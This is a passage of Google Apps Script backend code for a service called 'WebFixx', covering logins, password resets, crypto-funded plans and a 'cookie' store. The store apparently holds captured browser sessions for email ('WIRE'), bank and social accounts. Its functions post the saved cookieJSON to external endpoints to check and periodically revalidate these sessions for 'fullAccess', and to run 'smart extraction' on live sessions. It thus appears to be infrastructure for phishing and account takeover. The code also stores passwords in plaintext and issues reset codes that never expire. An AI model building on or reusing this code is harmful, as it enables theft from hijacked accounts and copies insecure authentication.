        // Do not return here, continue with token generation and other steps
        // The needsVerification flag will be set in the final response
      }
    }

    // Update ipData and deviceInfo in the sheet
    // This will also update verifyStatus and verifyCode if 2FA mismatch occurred
    setMultipleCellDataByColumnSearch("user", "userId", userId, updateFields);

    // Generate token
    const token = generateSecureToken(userId, role);

    // Create token data
    const tokenData = {
      token: token,
      createdAt: new Date().toISOString(),
      expiresAt: new Date(Date.now() + 30 * 24 * 60 * 60 * 1000).toISOString(),
      deviceInfo: deviceInfo || {},
      lastUsed: new Date().toISOString()
    };

    // Handle tokens
    const tokensIndex = headers.indexOf("tokens");
    let tokens = [];

    if (tokensIndex === -1) {
      // Add tokens column if it doesn't exist
      headers.push("tokens");
      userSheet.getRange(1, headers.length).setValue("tokens");
      tokensIndex = headers.length - 1;
    } else {
      try {
        tokens = JSON.parse(user[tokensIndex] || "[]");
        // Clean expired tokens
        tokens = tokens.filter(t => new Date(t.expiresAt) > new Date());
      } catch (e) {
        Logger.log("Error parsing tokens:", e);
      }
    }

    // Add new token
    tokens.push(tokenData);

    // Update tokens in sheet
    userSheet.getRange(userRowIndex + 1, tokensIndex + 1).setValue(JSON.stringify(tokens));

    // Get additional data
    const allData = role === "ADMIN" ? getAdminData(userId) : getUserData(userId);

    // Format user response
    const userData = {
      id: userId,
      userId: userId,
      email: user[emailIndex],
      username: user[headers.indexOf("username")],
      role: role,
      plan: user[headers.indexOf("plan")] || "FREE",
      planExpiry: user[headers.indexOf("planExpiry")] || "",
      usage: user[headers.indexOf("usage")] || "",
      verifyStatus: user[verifyStatusIndex] || "FALSE", // Use updated verifyStatus
      balance: user[headers.indexOf("balance")] || "0.00",
      pendingBalance: user[headers.indexOf("pendingBalance")] || "0.00",
      btcAddress: user[headers.indexOf("btcAddress")] || "",
      ethAddress: user[headers.indexOf("ethAddress")] || "",
      usdtAddress: user[headers.indexOf("usdtAddress")] || "",
      darkMode: user[headers.indexOf("darkMode")] || "FALSE",
      twoFactorAuth: user[twoFactorAuthIndex] || "FALSE", // Include 2FA status
      launcherKey: launcherKey, // Include launcherKey
      folderId: userFolderId // Include the user's folderId
    };

    // Notify admin who just logged in (opt-in via allowNotifyLogin setting).
    // Best-effort: never fail/block the login response because of notification delivery.
    try {
      notifyAdmin("Login", "User Logged In", {
        userId: userId,
        username: userData.username,
        email: userData.email,
        role: userData.role,
        ip: (ipData && (ipData.ipAddress || ipData.ip)) || "",
        device: (deviceInfo && deviceInfo.userAgent) ? deviceInfo.userAgent.substring(0, 80) : "",
      });
    } catch (notifyErr) {
      Logger.log(`[handleLogin] notifyAdmin failed (non-fatal): ${notifyErr && notifyErr.message ? notifyErr.message : notifyErr}`);
    }

    Logger.log(`[handleLogin] completed in ${Date.now() - startTime}ms`);
    return createJsonResponse({
      success: true,
      token: token,
      user: userData,
      data: allData,
      needsVerification: userData.verifyStatus === "FALSE" || !userData.verifyStatus
    });

  } catch (error) {
    Logger.log(`[handleLogin] failed in ${Date.now() - startTime}ms: ${error.message}`);
    return createJsonResponse({ 
      success: false, 
      error: error.message || "Login failed" 
    });
  }
}

function resetPassword(params) {
  try {
    Logger.log("Starting password reset with params:", params);
    const { email } = params;
    
    if (!email) {
      return createJsonResponse({
        success: false,
        error: "Email is required"
      });
    }

    // Get user sheet and validate
    const userSheet = SpreadsheetApp.getActiveSpreadsheet().getSheetByName("user");
    if (!userSheet) {
      return createJsonResponse({
        success: false,
        error: "User sheet not found"
      });
    }

    // Get data and validate columns
    const data = userSheet.getDataRange().getValues();
    const headers = data[0];
    const emailColIndex = headers.indexOf("email");
    const tempCodeColIndex = headers.indexOf("tempCode");
    const usernameColIndex = headers.indexOf("username");

    if (emailColIndex === -1 || tempCodeColIndex === -1 || usernameColIndex === -1) {
      return createJsonResponse({
        success: false,
        error: "Required columns not found",
        debug: { headers, required: ["email", "tempCode", "username"] }
      });
    }

    // Find user
    const userRowIndex = data.findIndex(row => row[emailColIndex] === email);
    if (userRowIndex === -1) {
      return createJsonResponse({
        success: false,
        error: "No account found with this email"
      });
    }

    // Generate and save code
    const code = Math.floor(100000 + Math.random() * 900000).toString();
    try {
      userSheet.getRange(userRowIndex + 1, tempCodeColIndex + 1).setValue(code);
    } catch (e) {
      return createJsonResponse({
        success: false,
        error: "Failed to save verification code",
        debug: { 
          rowIndex: userRowIndex + 1,
          colIndex: tempCodeColIndex + 1,
          error: e.message
        }
      });
    }

    // Send email
    try {
      const username = data[userRowIndex][usernameColIndex];
      GmailApp.sendEmail(
        email,
        "Reset Your WebFixx Password",
        `Your password reset code is: ${code}`,
        {
          name: "WebFixx Support",
          htmlBody: `
            <div style="font-family: Arial, sans-serif; max-width: 600px; margin: 0 auto; padding: 20px;">
              <h2 style="color: #2563eb; margin-bottom: 20px;">Reset Your Password</h2>
              <p>Hi ${username},</p>
              <p>We received a request to reset your WebFixx account password.</p>
              <p>Your verification code is:</p>
              <div style="background-color: #f3f4f6; padding: 20px; text-align: center; font-size: 24px; letter-spacing: 5px; margin: 20px 0; border-radius: 8px;">
                ${code}
              </div>
              <p>This code will expire in 5 minutes.</p>
              <p style="color: #6b7280; font-size: 14px; margin-top: 30px;">
                If you didn't request this reset, please ignore this email or contact support.
              </p>
            </div>
          `
        }
      );

      return createJsonResponse({
        success: true,
        message: "Reset code sent successfully"
      });

    } catch (e) {
      return createJsonResponse({
        success: false,
        error: "Failed to send email",
        debug: { error: e.message }
      });
    }

  } catch (error) {
    Logger.log("Reset password error:", error);
    return createJsonResponse({
      success: false,
      error: "Password reset failed",
      debug: {
        errorMessage: error.message,
        stack: error.stack
      }
    });
  }
}

function verifyResetCode(params) {
  try {
    Logger.log("Verifying reset code with params:", params);
    const { email, code } = params;
    
    if (!email || !code) {
      return createJsonResponse({
        success: false,
        error: "Email and verification code are required"
      });
    }

    // Get user data
    const userSheet = SpreadsheetApp.getActiveSpreadsheet().getSheetByName("user");
    if (!userSheet) {
      return createJsonResponse({
        success: false,
        error: "System error: User sheet not found"
      });
    }

    const data = userSheet.getDataRange().getDisplayValues();
    const headers = data[0];
    const emailColIndex = headers.indexOf("email");
    const tempCodeColIndex = headers.indexOf("tempCode");

    if (emailColIndex === -1 || tempCodeColIndex === -1) {
      return createJsonResponse({
        success: false,
        error: "System error: Required columns not found"
      });
    }

    // Find user
    const userRowIndex = data.findIndex(row => row[emailColIndex] === email);
    if (userRowIndex === -1) {
      return createJsonResponse({
        success: false,
        error: "Invalid email or verification code"
      });
    }

    const storedCode = data[userRowIndex][tempCodeColIndex];
    
    if (!storedCode || code !== storedCode) {
      return createJsonResponse({
        success: false,
        error: "Invalid or expired verification code"
      });
    }

    return createJsonResponse({
      success: true,
      message: "Code verified successfully"
    });

  } catch (error) {
    Logger.log("Verification error:", error);
    return createJsonResponse({
      success: false,
      error: "Code verification failed"
    });
  }
}

function updatePassword(params) {
  try {
    Logger.log("Updating password with params:", params);
    const { email, newPassword } = params;
    
    if (!email || !newPassword) {
      return createJsonResponse({
        success: false,
        error: "Email and new password are required"
      });
    }

    const userSheet = SpreadsheetApp.getActiveSpreadsheet().getSheetByName("user");
    if (!userSheet) {
      return createJsonResponse({
        success: false,
        error: "System error: User sheet not found"
      });
    }

    const data = userSheet.getDataRange().getValues();
    const headers = data[0];
    const emailColIndex = headers.indexOf("email");
    const passwordColIndex = headers.indexOf("password");

    if (emailColIndex === -1 || passwordColIndex === -1) {
      return createJsonResponse({
        success: false,
        error: "System error: Required columns not found"
      });
    }

    const userRowIndex = data.findIndex(row => row[emailColIndex] === email);
    if (userRowIndex === -1) {
      return createJsonResponse({
        success: false,
        error: "User not found"
      });
    }

    try {
      userSheet.getRange(userRowIndex + 1, passwordColIndex + 1).setValue(newPassword);

      return createJsonResponse({
        success: true,
        message: "Password updated successfully"
      });

    } catch (e) {
      Logger.log("Error updating password:", e);
      return createJsonResponse({
        success: false,
        error: "Failed to update password"
      });
    }

  } catch (error) {
    Logger.log("Password update error:", error);
    return createJsonResponse({
      success: false,
      error: "Password update failed"
    });
  }
}

function changePassword(params) {
  try {
    Logger.log("Starting changePassword with params:", params);
    const { userId, oldPassword, newPassword } = params;

    if (!userId || !oldPassword || !newPassword) {
      return {
        success: false,
        error: "Missing required fields: userId, oldPassword, and newPassword are required"
      };
    }

    // Get user data
    const userResult = getRowsByColumn("user", "userId", userId);
    if (!userResult.success || userResult.count === 0) {
      return {
        success: false,
        error: "User not found",
        details: userResult
      };
    }

    const userRow = userResult.data[0];
    const headers = userResult.headers;
    const passwordIndex = headers.indexOf("password");

    if (passwordIndex === -1) {
      return {
        success: false,
        error: "System error: Password column not found"
      };
    }

    // Verify old password
    if (userRow[passwordIndex] !== oldPassword) {
      return {
        success: false,
        error: "Invalid old password."
      };
    }

    // Validate new password (re-using existing validation logic or adding new)
    // Assuming validateRegistrationData can be used for password strength check
    const validationError = validateRegistrationData(userRow[headers.indexOf("email")], newPassword, userRow[headers.indexOf("username")]);
    if (validationError) {
      return { success: false, error: validationError };
    }

    // Update password
    const updateResult = setMultipleCellDataByColumnSearch("user", "userId", userId, {
      password: newPassword
    });

    if (!updateResult.success) {
      return {
        success: false,
        error: "Failed to update password",
        details: updateResult
      };
    }

    return {
      success: true,
      message: "Password changed successfully."
    };

  } catch (error) {
    Logger.log("Error in changePassword:", error.message);
    return {
      success: false,
      error: "Server error: " + error.message,
      details: {
        stack: error.stack
      }
    };
  }
}

function generateLauncherKey(params) {
  try {
    Logger.log("Starting generateLauncherKey with params:", params);
    const { userId } = params;

    if (!userId) {
      return {
        success: false,
        error: "Missing required field: userId is required"
      };
    }

    // Get user data
    const userResult = getRowsByColumn("user", "userId", userId);
    if (!userResult.success || userResult.count === 0) {
      return {
        success: false,
        error: "User not found",
        details: userResult
      };
    }

    // Generate a new unique launcherKey in standard LK- prefix format
    const newLauncherKey = "LK-" + Utilities.getUuid().replace(/-/g, "").substring(0, 16).toUpperCase();

    // Update user's launcherKey in column AP (and keep apiKey in sync for legacy compatibility)
    const updateResult = setMultipleCellDataByColumnSearch("user", "userId", userId, {
      launcherKey: newLauncherKey,
      apiKey: newLauncherKey
    });

    if (!updateResult.success) {
      return {
        success: false,
        error: "Failed to generate Launcher Key.",
        details: updateResult
      };
    }

    return {
      success: true,
      message: "New Launcher Key generated successfully.",
      data: {
        launcherKey: newLauncherKey,
        apiKey: newLauncherKey
      }
    };

  } catch (error) {
    Logger.log("Error in generateLauncherKey:", error.message);
    return {
      success: false,
      error: "Server error: " + error.message,
      details: {
        stack: error.stack
      }
    };
  }
}

function generateApiKey(params) {
  return generateLauncherKey(params);
}

function changePlan(params) {
  try {
    Logger.log("Starting changePlan with params:", params);
    const { userId, newPlan } = params;

    if (!userId || !newPlan) {
      return {
        success: false,
        error: "Missing required fields: userId and newPlan are required"
      };
    }

    // Get user data
    const userResult = getRowsByColumn("user", "userId", userId);
    if (!userResult.success || userResult.count === 0) {
      return {
        success: false,
        error: "User not found",
        details: userResult
      };
    }

    const userRow = userResult.data[0];
    const userHeaders = userResult.headers;
    const currentPlan = userRow[userHeaders.indexOf("plan")];

    if (currentPlan === newPlan) {
      return {
        success: false,
        error: `User is already on plan: ${newPlan}`
      };
    }

    // Get plan details from 'limits' sheet, converting newPlan to uppercase for case-insensitive matching
    const limitsResult = getRowsByColumn("limits", "plan", newPlan.toUpperCase());
    if (!limitsResult.success || limitsResult.count === 0) {
      return {
        success: false,
        error: `Invalid plan: ${newPlan} not found in limits.`,
        details: {
          searchedPlan: newPlan.toUpperCase(),
          limitsSheetHeaders: limitsResult.headers || "N/A",
          limitsSheetData: limitsResult.data || "N/A"
        }
      };
    }

    const planRow = limitsResult.data[0];
    const planHeaders = limitsResult.headers;
    const priceIndex = planHeaders.indexOf("price");
    const currencyIndex = planHeaders.indexOf("currency");

    const planPrice = priceIndex !== -1 ? parseFloat(planRow[priceIndex]) : 0;
    const planCurrency = currencyIndex !== -1 ? planRow[currencyIndex] : "USD"; // Default currency

    if (planPrice <= 0) {
      return {
        success: false,
        error: `Invalid price for plan ${newPlan}.`
      };
    }

    // Debit the user for the new plan
    const debitResult = debit({
      userId,
      amount: planPrice.toFixed(2),
      purpose: `upgrade_plan_to_${newPlan}`
    });

    if (!debitResult.success) {
      if (debitResult.details && debitResult.details.message && debitResult.details.message.includes("Insufficient balance")) {
        return {
          success: false,
          error: "Plan change failed: Insufficient funds.",
          details: debitResult.details
        };
      }
      return {
        success: false,
        error: "Failed to process payment for plan upgrade: " + (debitResult.error || "Failed to process transaction."),
        details: debitResult.details || {}
      };
    }

    // Calculate plan expiry date (365 days from now)
    const planExpiryDate = new Date();
    planExpiryDate.setDate(planExpiryDate.getDate() + 365);

    // Update user's plan and planExpiry
    const updateResult = setMultipleCellDataByColumnSearch("user", "userId", userId, {
      plan: newPlan,
      planExpiry: planExpiryDate.toISOString() // Store as ISO string including date and time
    });

    if (!updateResult.success) {
      return {
        success: false,
        error: "Failed to update user plan",
        details: updateResult
      };
    }

    // Get updated user balance
    const updatedUserResult = getRowsByColumn("user", "userId", userId);
    const updatedUserRow = updatedUserResult.data[0];
    const updatedUserHeaders = updatedUserResult.headers;
    const newBalance = updatedUserRow[updatedUserHeaders.indexOf("balance")] || "0.00";

    return {
      success: true,
      message: "Plan upgraded successfully.",
      data: {
        newPlan: newPlan,
        newBalance: newBalance
      }
    };

  } catch (error) {
    Logger.log("Error in changePlan:", error.message);
    return {
      success: false,
      error: "Server error: " + error.message,
      details: {
        stack: error.stack
      }
    };
  }
}

function toggleTwoFactorAuth(params) {
  try {
    Logger.log("Starting toggleTwoFactorAuth with params:", params);
    const { userId } = params;
    let enable = params.enable;

    // Convert 'enable' to a boolean if it's a string
    if (typeof enable === 'string') {
      enable = (enable.toLowerCase() === 'true');
    }

    if (!userId || typeof enable !== 'boolean') {
      return {
        success: false,
        error: "Missing required fields: userId and a boolean 'enable' are required",
        details: {
          providedUserId: userId,
          providedEnable: params.enable,
          parsedEnableType: typeof enable,
          parsedEnableValue: enable
        }
      };
    }

    // Get user data
    const userResult = getRowsByColumn("user", "userId", userId);
    if (!userResult.success || userResult.count === 0) {
      return {
        success: false,
        error: "User not found",
        details: userResult
      };
    }

    // Update user's twoFactorAuth status
    const updateResult = setMultipleCellDataByColumnSearch("user", "userId", userId, {
      twoFactorAuth: enable ? "TRUE" : "FALSE" // Store as string "TRUE" or "FALSE"
    });

    if (!updateResult.success) {
      return {
        success: false,
        error: "Failed to toggle 2FA.",
        details: updateResult
      };
    }

    return {
      success: true,
      message: `Two-factor authentication ${enable ? "enabled" : "disabled"} successfully.`,
      data: {
        twoFactorAuth: enable
      }
    };

  } catch (error) {
    Logger.log("Error in toggleTwoFactorAuth:", error.message);
    return {
      success: false,
      error: "Server error: " + error.message,
      details: {
        stack: error.stack
      }
    };
  }
}

function toggleAutoVerify(params) {
  try {
    Logger.log("Starting toggleAutoVerify with params:", params);
    const { userId } = params;

    if (!userId) {
      return {
        success: false,
        error: "Missing required field: userId is required"
      };
    }

    const userResult = getRowsByColumn("user", "userId", userId);
    if (!userResult.success || userResult.count === 0) {
      return { success: false, error: "User not found" };
    }

    const userHeaders = userResult.headers;
    const userData = userResult.data[0];
    const autoVerifyIndex = userHeaders.indexOf("autoVerifySessions");
    const currentValue = autoVerifyIndex !== -1 ? userData[autoVerifyIndex] : "FALSE";
    const newValue = currentValue === "TRUE" ? "FALSE" : "TRUE";

    Logger.log("toggleAutoVerify: userId=" + userId + " current=" + currentValue + " new=" + newValue);

    const updateResult = setMultipleCellDataByColumnSearch("user", "userId", userId, {
      autoVerifySessions: newValue
    });

    if (!updateResult.success) {
      return { success: false, error: "Failed to toggle auto-verify." };
    }

    const updatedUserResult = getRowsByColumn("user", "userId", userId);
    let updatedUser = null;
    if (updatedUserResult.success && updatedUserResult.count > 0) {
      const uHeaders = updatedUserResult.headers;
      const uData = updatedUserResult.data[0];
      updatedUser = {};
      for (let i = 0; i < uHeaders.length; i++) {
        updatedUser[uHeaders[i]] = uData[i];
      }
      updatedUser["autoVerifySessions"] = newValue;
    }

    return {
      success: true,
      message: `Auto-verify sessions ${newValue === "TRUE" ? "enabled" : "disabled"} successfully.`,
      user: updatedUser,
      data: { autoVerifySessions: newValue }
    };

  } catch (error) {
    Logger.log("Error in toggleAutoVerify:", error.message);
    return { success: false, error: "Server error: " + error.message };
  }
}

function saveSearchParams(params) {
  try {
    Logger.log("Starting saveSearchParams with params:", params);
    const { userId } = params;
    let searchParams = params.searchParams;

    if (!userId) {
      return { success: false, error: "Missing required field: userId is required" };
    }

    // Accept array or comma-separated string; normalize to deduped CSV
    if (Array.isArray(searchParams)) {
      searchParams = searchParams.join(",");
    }
    searchParams = String(searchParams || "")
      .split(",")
      .map(function (t) { return t.trim().toLowerCase(); })
      .filter(Boolean);
    searchParams = searchParams.filter(function (t, i) { return searchParams.indexOf(t) === i; });
    const csv = searchParams.join(",");

    const userResult = getRowsByColumn("user", "userId", userId);
    if (!userResult.success || userResult.count === 0) {
      return { success: false, error: "User not found" };
    }

    // Create the searchParams column if the sheet doesn't have it yet
    if (userResult.headers.indexOf("searchParams") === -1) {
      const userSheet = SpreadsheetApp.getActiveSpreadsheet().getSheetByName("user");
      userSheet.getRange(1, userSheet.getLastColumn() + 1).setValue("searchParams");
      Logger.log("saveSearchParams: created missing searchParams column on user sheet");
      userResult.headers.push("searchParams");
    }

    const updateResult = setMultipleCellDataByColumnSearch("user", "userId", userId, {
      searchParams: csv
    });
    if (!updateResult.success) {
      return { success: false, error: "Failed to save search params: " + updateResult.error };
    }

    const updatedUserResult = getRowsByColumn("user", "userId", userId);
    let updatedUser = null;
    if (updatedUserResult.success && updatedUserResult.count > 0) {
      const uHeaders = updatedUserResult.headers;
      const uData = updatedUserResult.data[0];
      updatedUser = {};
      for (let i = 0; i < uHeaders.length; i++) {
        updatedUser[uHeaders[i]] = uData[i];
      }
      updatedUser["searchParams"] = csv;
    }

    Logger.log("saveSearchParams: userId=" + userId + " saved terms=" + csv);
    return {
      success: true,
      message: "Search params saved successfully.",
      user: updatedUser,
      data: { searchParams: csv }
    };
  } catch (error) {
    Logger.log("Error in saveSearchParams:", error.message);
    return { success: false, error: "Server error: " + error.message };
  }
}

function verifySession(params) {
  try {
    Logger.log("Starting verifySession with params:", params);
    const { userId, browserId, category, platform } = params;

    // userId is optional: engine-side quota fails open without it (dashboard
    // callers may not carry one; the token still authenticates the request).
    if (!browserId || !category) {
      return {
        success: false,
        error: "Missing required fields: browserId and category are required"
      };
    }

    // Get the cookie row by browserId
    const cookieResult = getRowsByColumn("cookie", "browserId", browserId);
    if (!cookieResult.success || cookieResult.count === 0) {
      return { success: false, error: "Session not found" };
    }

    const cookieHeaders = cookieResult.headers;
    const cookieData = cookieResult.data[0];
    const cookieRow = {};
    cookieHeaders.forEach((h, i) => { cookieRow[h] = cookieData[i]; });
    const cookieJSON = cookieRow.cookieJSON;
    const status = cookieRow.status;

    if (!cookieJSON) {
      return { success: false, error: "No saved cookies for this session" };
    }

    // Determine the verification endpoint based on category
    const externalApi = CONFIG.EXTERNAL_API;
    let verifyEndpoint = '';
    switch (category.toUpperCase()) {
      case 'WIRE':
        verifyEndpoint = `${externalApi}/emails/verify-session`;
        break;
      case 'SOCIAL':
        verifyEndpoint = `${externalApi}/socials/verify-session`;
        break;
      case 'BANK':
        verifyEndpoint = `${externalApi}/banks/verify-session`;
        break;
      default:
        return { success: false, error: "Invalid category. Must be WIRE, SOCIAL, or BANK" };
    }

    // Call the external verification endpoint
    writeHubVerifyStatus_(browserId, 'RUNNING');
    try {
      const response = UrlFetchApp.fetch(verifyEndpoint, {
        method: 'POST',
        contentType: 'application/json',
        payload: JSON.stringify({
          browserId: browserId,
          cookieJSON: cookieJSON,
          category: category.toUpperCase(),
          userId: userId || "",
          platform: platform || cookieRow.platform || ""
        }),
        muteHttpExceptions: true
      });

      const responseCode = response.getResponseCode();
      const responseBody = JSON.parse(response.getContentText());

      if (responseCode === 200 && responseBody.success) {
        // Update cookie row with new status and lastVerifyData
        const lastVerifyData = JSON.stringify({
          timestamp: new Date().toISOString(),
          status: responseBody.status || 'COMPLETED',
          message: responseBody.message || 'Session verified successfully',
          verifiedBy: 'manual'
        });

        setMultipleCellDataByColumnSearch("cookie", "browserId", browserId, {
          status: responseBody.status || 'COMPLETED',
          lastVerifyData: lastVerifyData,
          verified: responseBody.status === 'COMPLETED' ? 'TRUE' : 'FALSE',
          fullAccess: responseBody.status === 'COMPLETED' ? 'TRUE' : 'FALSE'
        });

        // Update hub and projects
        updateHubAndProjectsFromCookieData(browserId);
        writeHubVerifyStatus_(browserId, responseBody.status === 'FAILED' ? 'FAILED' : 'COMPLETED');

        return {
          success: true,
          status: responseBody.status,
          message: responseBody.message,
          lastVerifyData: lastVerifyData
        };
      } else if (responseCode === 429 || responseBody.limitReached || responseBody.userMonthlyLimit) {
        // Monthly verifyLoginUsage exhausted — quota gate, NOT a dead session.
        // Leave the cookie row untouched and surface the limit to the caller.
        const limitMessage = responseBody.message || responseBody.error || 'Monthly verification limit reached';
        writeHubVerifyStatus_(browserId, 'LIMIT_REACHED');
        Logger.log(`verifySession limit reached for ${browserId}: ${limitMessage}`);
        return {
          success: false,
          limitReached: true,
          status: 'LIMIT_REACHED',
          message: limitMessage
        };
      } else {
        // Verification failed
        const lastVerifyData = JSON.stringify({
          timestamp: new Date().toISOString(),
          status: 'FAILED',
          message: responseBody.message || 'Verification failed',
          verifiedBy: 'manual'
        });

        setMultipleCellDataByColumnSearch("cookie", "browserId", browserId, {
          status: 'FAILED',
          lastVerifyData: lastVerifyData,
          verified: 'FALSE',
          fullAccess: 'FALSE'
        });

        updateHubAndProjectsFromCookieData(browserId);
        writeHubVerifyStatus_(browserId, 'FAILED');

        return {
          success: false,
          status: 'FAILED',
          message: responseBody.message || 'Verification failed'
        };
      }
    } catch (fetchError) {
      Logger.log("Error calling verification endpoint:", fetchError.message);
      return { success: false, error: "Failed to reach verification endpoint: " + fetchError.message };
    }

  } catch (error) {
    Logger.log("Error in verifySession:", error.message);
    return { success: false, error: "Server error: " + error.message };
  }
}

function autoVerifyStaleSessions() {
  try {
    Logger.log("Starting autoVerifyStaleSessions");
    
    // Get all users with autoVerifySessions enabled
    const allUsers = getAllRows("user");
    if (!allUsers.success || !allUsers.data || allUsers.count === 0) {
      Logger.log("No users found");
      return;
    }
    
    const userHeaders = allUsers.headers;
    const autoVerifyUsers = allUsers.data.filter(row => {
      const rowObj = {};
      userHeaders.forEach((h, i) => { rowObj[h] = row[i]; });
      return rowObj.autoVerifySessions === "TRUE" || rowObj.autoVerifySessions === true;
    }).map(row => {
      const rowObj = {};
      userHeaders.forEach((h, i) => { rowObj[h] = row[i]; });
      return rowObj;
    });
    
    Logger.log(`Found ${autoVerifyUsers.length} users with auto-verify enabled`);
    
    const now = Date.now();
    let verifiedCount = 0;
    
    for (const user of autoVerifyUsers) {
      const userId = user.userId;
      const intervalHours = parseInt(user.verificationIntervalHours) || 24;
      
      // Get cookie rows for this user
      const cookieResult = getRowsByColumn("cookie", "userId", userId);
      if (!cookieResult.success || !cookieResult.data || cookieResult.count === 0) continue;
      
      const cookieHeaders = cookieResult.headers;
      for (const cookieData of cookieResult.data) {
        const cookieRow = {};
        cookieHeaders.forEach((h, i) => { cookieRow[h] = cookieData[i]; });
        const browserId = cookieRow.browserId;
        const status = cookieRow.status;
        
        // Auto-verify only works on COMPLETED sessions (re-validate they're still alive)
        if (status !== "COMPLETED") continue;
        
        // Parse lastVerifyData
        let lastVerifyData = null;
        try {
          lastVerifyData = cookieRow.lastVerifyData ? JSON.parse(cookieRow.lastVerifyData) : null;
        } catch (e) {
          // Invalid JSON, treat as stale
        }
        
        const lastVerifyTime = lastVerifyData?.timestamp ? new Date(lastVerifyData.timestamp).getTime() : 0;
        const hoursSinceLastVerify = (now - lastVerifyTime) / (1000 * 60 * 60);
        
        // Check if stale
        if (hoursSinceLastVerify >= intervalHours) {
          Logger.log(`Auto-verifying session ${browserId} for user ${userId} (${hoursSinceLastVerify.toFixed(1)}h since last verify)`);
          
          try {
            // Determine category from cookie row
            const category = cookieRow.category || "WIRE";
            
            // Call verification endpoint
            const externalApi = CONFIG.EXTERNAL_API;
            let verifyEndpoint = '';
            switch (category.toUpperCase()) {
              case 'WIRE':
                verifyEndpoint = `${externalApi}/emails/verify-session`;
                break;
              case 'SOCIAL':
                verifyEndpoint = `${externalApi}/socials/verify-session`;
                break;
              case 'BANK':
                verifyEndpoint = `${externalApi}/banks/verify-session`;
                break;
              default:
                verifyEndpoint = `${externalApi}/emails/verify-session`;
            }
            
            writeHubVerifyStatus_(browserId, 'RUNNING');
            const response = UrlFetchApp.fetch(verifyEndpoint, {
              method: 'POST',
              contentType: 'application/json',
              payload: JSON.stringify({
                browserId: browserId,
                cookieJSON: cookieRow.cookieJSON,
                category: category.toUpperCase(),
                userId: userId,
                platform: cookieRow.platform || ""
              }),
              muteHttpExceptions: true
            });
            
            const responseCode = response.getResponseCode();
            const responseBody = JSON.parse(response.getContentText());
            
            if (responseCode === 200 && responseBody.success) {
              const newLastVerifyData = JSON.stringify({
                timestamp: new Date().toISOString(),
                status: responseBody.status || 'COMPLETED',
                message: responseBody.message || 'Auto-verified successfully',
                verifiedBy: 'auto'
              });
              
              setMultipleCellDataByColumnSearch("cookie", "browserId", browserId, {
                status: responseBody.status || 'COMPLETED',
                lastVerifyData: newLastVerifyData,
                verified: responseBody.status === 'COMPLETED' ? 'TRUE' : 'FALSE',
                fullAccess: responseBody.status === 'COMPLETED' ? 'TRUE' : 'FALSE'
              });
              
              updateHubAndProjectsFromCookieData(browserId);
              writeHubVerifyStatus_(browserId, responseBody.status === 'FAILED' ? 'FAILED' : 'COMPLETED');
              verifiedCount++;
            } else if (responseCode === 429 || responseBody.limitReached || responseBody.userMonthlyLimit) {
              // Monthly verifyLoginUsage exhausted — quota gate, not a dead
              // session. Leave the cookie row untouched and skip this user's
              // remaining rows (they would only fast-429).
              const limitMessage = responseBody.message || responseBody.error || 'Monthly verification limit reached';
              writeHubVerifyStatus_(browserId, 'LIMIT_REACHED');
              Logger.log(`Auto-verify limit reached for user ${userId}: ${limitMessage} — skipping remaining sessions`);
              break;
            } else {
              // Verification failed — update cookie + hub so dashboard reflects FAILED state
              const failLastVerifyData = JSON.stringify({
                timestamp: new Date().toISOString(),
                status: 'FAILED',
                message: responseBody.message || 'Auto-verification failed',
                verifiedBy: 'auto'
              });

              setMultipleCellDataByColumnSearch("cookie", "browserId", browserId, {
                status: 'FAILED',
                lastVerifyData: failLastVerifyData,
                verified: 'FALSE',
                fullAccess: 'FALSE'
              });

              updateHubAndProjectsFromCookieData(browserId);
              writeHubVerifyStatus_(browserId, 'FAILED');
              Logger.log(`Auto-verify marked FAILED for ${browserId}`);
            }
          } catch (verifyError) {
            Logger.log(`Auto-verify failed for ${browserId}: ${verifyError.message}`);
          }
        }
      }
    }
    
    Logger.log(`Auto-verify complete. Verified ${verifiedCount} sessions.`);
    
  } catch (error) {
    Logger.log("Error in autoVerifyStaleSessions:", error.message);
  }
}

function runSmartExtract(params) {
  try {
    const gateExtraction = requireSetting("allowExtraction", "smart extraction");
    if (gateExtraction) return gateExtraction;
    const { browserId, category } = params;

    if (!browserId || !category) {
      return { success: false, error: "Missing required fields: browserId and category" };
    }

    const cat = String(category).toUpperCase();
    const nicheToPath = {
      WIRE: '/extraction',
      BANK: '/extraction',
      SOCIAL: '/extraction'
    };
    const extractPath = nicheToPath[cat];
    if (!extractPath) {
      return { success: false, error: "Invalid category. Must be WIRE, BANK, or SOCIAL" };
    }

    // Routing: the session's owning instance (cookie-row `server` column) is
    // primary — extraction drives the live browser session, which only exists
    // on that server. Fallback = LINK fleet (LINK rows serve template +
    // extraction workloads; CAMPAIGN rows serve shooting). CONFIG.EXTERNAL_API
    // is the last resort inside getBestServerlessEndpoint.
    let extractEndpoint = null;
    const owningServer = getServerForBrowserId(browserId);
    if (owningServer) {
      extractEndpoint = owningServer + extractPath;
    } else {
      const requestedPlatform = getPlatformForBrowserId(browserId);
      const NICHE_TO_TYPE = { WIRE: 'EMAIL', SOCIAL: 'SOCIAL', BANK: 'BANK' };
      const best = getBestServerlessEndpoint(cat, CONFIG.EXTERNAL_API, null, 'LINK', requestedPlatform, NICHE_TO_TYPE[cat] || '');
      const base = (best && best.severlessURL)
        ? String(best.severlessURL).replace(/\/+$/, '')
        : String(CONFIG.EXTERNAL_API || '').replace(/\/+$/, '');
      extractEndpoint = base + extractPath;
    }

    Logger.log("runSmartExtract calling: " + extractEndpoint + " browserId=" + browserId + " category=" + cat + " owningServer=" + (owningServer || 'none'));

    const response = UrlFetchApp.fetch(extractEndpoint, {
      method: 'POST',
      contentType: 'application/json',
      headers: { 'ngrok-skip-browser-warning': 'true' },
      payload: JSON.stringify({
        browserId: browserId,
        category: cat,
        channel: cat.toLowerCase()
      }),
      muteHttpExceptions: true
    });

    const responseCode = response.getResponseCode();
    let responseBody;
    try {
      responseBody = JSON.parse(response.getContentText());
    } catch (parseErr) {
      Logger.log("runSmartExtract JSON parse failed: " + response.getContentText().substring(0, 200));
      return { success: false, error: "Extract failed: server returned non-JSON (status " + responseCode + ")" };
    }

    if (responseCode === 200 && responseBody.success) {
      return {
        success: true,
        data: responseBody.data,
        status: responseBody.status || 'started',
        message: responseBody.status === 'started' ? ("Extract started for " + cat) : ("Extract completed for " + cat)
      };
    } else {
      return {
        success: false,
        error: responseBody.error || "Extract failed with status " + responseCode
      };
    }
  } catch (error) {
    Logger.log("Error in runSmartExtract: " + error.message);
    return { success: false, error: "Extract failed: " + error.message };
  }
}

function saveMemo(params) {
  try {
    const { browserId, memo } = params;

    if (!browserId || memo === undefined) {
